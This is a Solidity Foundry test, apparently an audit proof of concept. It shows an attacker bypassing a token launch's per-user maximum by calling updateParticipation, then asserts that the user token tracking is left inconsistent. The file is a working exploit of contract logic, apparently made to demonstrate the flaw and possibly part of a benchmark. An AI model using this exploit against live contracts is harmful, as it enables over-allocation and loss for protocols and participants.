// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L06_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);
    bytes32 internal constant GROUP_ID = keccak256("exploit-group");
    bytes32 internal constant PART_ID_1 = keccak256("exploit-part-1");
    bytes32 internal constant PART_ID_2 = keccak256("exploit-part-2");
    bytes32 internal constant USER_ID = keccak256("exploit-user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Fund attacker with a small amount of currency.
        vm.prank(admin.addr);
        currency.transfer(attacker, 1e18);

        _createGroupWithTinyPrice();
        _attackerParticipates();
        _attackerUpdatesAboveMax();

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP_ID);
        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "maxTokenAmountPerUser not exceeded");

        uint256 tracked = launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID);
        assertLt(tracked, info.tokenAmount, "userTokens tracking should be inconsistent");
    }

    function _createGroupWithTinyPrice() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _attackerParticipates() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attackerUpdatesAboveMax() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 5000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
